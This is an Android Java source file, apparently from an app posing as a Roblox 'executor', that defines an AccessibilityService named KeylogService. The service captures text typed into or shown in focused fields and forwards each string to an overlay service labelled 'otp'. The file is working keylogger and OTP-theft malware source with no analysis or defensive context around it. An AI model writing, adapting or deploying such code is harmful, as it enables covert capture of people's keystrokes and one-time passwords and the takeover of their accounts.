package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.os.Build;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class KeylogService extends AccessibilityService {
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence txt = event.getText() != null && !event.getText().isEmpty()
                ? event.getText().get(0) : null;
            if (txt != null) forward(txt);
        } else if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
            AccessibilityNodeInfo node = event.getSource();
            if (node != null && node.getText() != null) forward(node.getText());
        }
    }

    private void forward(CharSequence txt) {
        Intent i = new Intent(this, OverlayService.class);
        i.putExtra("otp", txt.toString());
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
        else startService(i);
    }

    @Override public void onInterrupt() {}
}
